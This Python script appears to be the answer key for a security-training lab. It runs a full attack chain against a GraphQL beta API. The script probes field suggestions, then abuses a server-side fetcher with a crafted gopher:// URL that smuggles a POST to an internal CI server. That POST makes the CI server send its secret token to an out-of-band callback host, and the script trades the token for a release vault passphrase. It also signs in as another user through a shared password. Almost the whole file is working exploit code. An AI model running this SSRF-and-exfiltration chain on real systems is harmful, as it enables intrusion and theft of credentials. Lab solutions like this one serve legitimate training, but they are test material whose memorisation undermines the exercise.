#!/usr/bin/env python3
"""GQL-INS-02 solution: the beta API's previewSyncSource fetches with libcurl (every protocol) and answers only ok.
Four steps, as Priya Nair (Bluefin Analytics has the beta API):

1. Field suggestions on /graphql/beta reveal previewSyncSource(url:) { ok } and connectCi(token:).
2. previewSyncSource with gopher://ci.nexalink.internal:8080/_POST /api/hooks/test … {"url": "http://<label>.cb.oast.test/"}
   makes the CI server send its test hook.
3. The hook arrives at the academy's callback listener with X-CI-Token: <hook token>.
4. connectCi(token: <hook token>) returns the release vault passphrase.

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password …

--user is replaced by priya.nair when that account has no beta API (the published accounts share one password).
Standard library only. Exit 0 once the academy shows the lab solved; 1 when the patched build refuses."""
import argparse
import html
import http.cookiejar
import json
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB = "gql-ins-02-ci-hook"
CSRF = re.compile(r'name="csrf[-_]token"\s+(?:content|value)="([^"]+)"')
BETA_USER = "priya.nair"


class Client:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}),
                                                  urllib.request.HTTPCookieProcessor(self.jar))

    def call(self, method: str, path: str, data=None, headers=None, timeout: float = 60):
        body = urllib.parse.urlencode(data).encode() if isinstance(data, dict) else data
        hdrs = dict(headers or {})
        if isinstance(data, dict):
            hdrs.setdefault("Content-Type", "application/x-www-form-urlencoded")
        req = urllib.request.Request(self.base + path, data=body, method=method, headers=hdrs)
        try:
            with self.opener.open(req, timeout=timeout) as r:
                return r.status, r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")

    def csrf(self, path: str = "/") -> str:
        for _attempt in range(5):
            m = CSRF.search(self.call("GET", path)[1])
            if m:
                return html.unescape(m.group(1))
            time.sleep(2)
        sys.exit(f"no CSRF token on {path}")


def sign_in(app: Client, user: str, password: str) -> str:
    token = app.csrf("/login")
    app.call("POST", "/login", {"username": user, "password": password, "csrf_token": token})
    csrf = app.csrf("/")
    _s, page = app.call("POST", "/settings/api-keys", {"name": "beta sync", "csrf_token": csrf})
    m = re.search(r'id="new-key">([^<]+)<', page)
    if not m:
        for key_id in re.findall(r'/settings/api-keys/(\d+)/revoke', app.call("GET", "/settings/api-keys")[1]):
            app.call("POST", f"/settings/api-keys/{key_id}/revoke", {"csrf_token": csrf})
        _s, page = app.call("POST", "/settings/api-keys", {"name": "beta sync", "csrf_token": csrf})
        m = re.search(r'id="new-key">([^<]+)<', page)
    if not m:
        sys.exit("could not create an API key")
    return html.unescape(m.group(1)).strip()


def solved(academy: Client, timeout: float = 20) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, text = academy.call("GET", f"/labs/{LAB}/status")
        if status == 200 and json.loads(text).get("solved"):
            return True
        time.sleep(1)
    return False


def beta(app: Client, key: str, query: str, variables: dict | None = None) -> dict:
    body = json.dumps({"query": query, "variables": variables or {}}).encode()
    status, text = app.call("POST", "/graphql/beta", body, {"Authorization": f"Bearer {key}",
                                                            "Content-Type": "application/json"})
    try:
        return json.loads(text)
    except ValueError:
        return {"errors": [{"message": f"HTTP {status}"}]}


def hook_request(callback: str) -> str:
    body = json.dumps({"url": callback}, separators=(",", ":"))
    raw = "\r\n".join(["POST /api/hooks/test HTTP/1.1", "Host: ci.nexalink.internal:8080",
                       "Content-Type: application/json", f"Content-Length: {len(body.encode())}",
                       "Connection: close", "", body])
    return "gopher://ci.nexalink.internal:8080/_" + urllib.parse.quote(raw, safe="")


def wait_token(academy: Client, label: str, timeout: float = 20) -> str:
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, text = academy.call("GET", "/callbacks?format=json", headers={"Accept": "application/json"})
        if status == 200:
            for item in json.loads(text).get("callbacks") or []:
                if label not in str(item.get("host", "")):
                    continue
                for pair in item.get("headers") or []:
                    if len(pair) == 2 and str(pair[0]).lower() == "x-ci-token":
                        return str(pair[1]).strip()
        time.sleep(1)
    return ""


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--app", required=True)
    ap.add_argument("--academy", required=True)
    ap.add_argument("--user", default=BETA_USER)
    ap.add_argument("--password", required=True)
    args = ap.parse_args()
    app, academy = Client(args.app), Client(args.academy)
    key = sign_in(app, args.user, args.password)
    if "beta API is not enabled" in json.dumps(beta(app, key, "{ betaFeatures }")):
        app = Client(args.app)
        key = sign_in(app, BETA_USER, args.password)
        print(f"   {args.user} has no beta API; signed in as {BETA_USER}")

    hints = [e.get("message", "") for q in ('{ previewSource(url: "x") { ok } }',
                                            'mutation { connectCI(token: "x") { connected } }')
             for e in beta(app, key, q).get("errors") or []]
    print("1. suggestions:", " | ".join(hints))

    label = "t" + secrets.token_hex(5)
    callback = f"http://{label}.cb.oast.test/"
    result = beta(app, key, "query($u: String!) { previewSyncSource(url: $u) { ok } }", {"u": hook_request(callback)})
    ok = ((result.get("data") or {}).get("previewSyncSource") or {}).get("ok")
    print(f"2. previewSyncSource(gopher://ci.nexalink.internal:8080/_POST /api/hooks/test …): ok={ok} "
          f"{result.get('errors') or ''}")
    if not ok:
        return 1

    token = wait_token(academy, label)
    if not token:
        print("3. no hook arrived at the callback listener")
        return 1
    print(f"3. the CI server's hook arrived at {label}.cb.oast.test with X-CI-Token: {token}")

    result = beta(app, key, "mutation($t: String!) { connectCi(token: $t) { connected integration "
                            "releaseVaultPassphrase } }", {"t": token})
    passphrase = ((result.get("data") or {}).get("connectCi") or {}).get("releaseVaultPassphrase")
    print(f"4. connectCi: {passphrase or result.get('errors')}")
    if passphrase and solved(academy):
        print("solved")
        return 0
    print("the academy does not show the lab solved")
    return 1


if __name__ == "__main__":
    sys.exit(main())
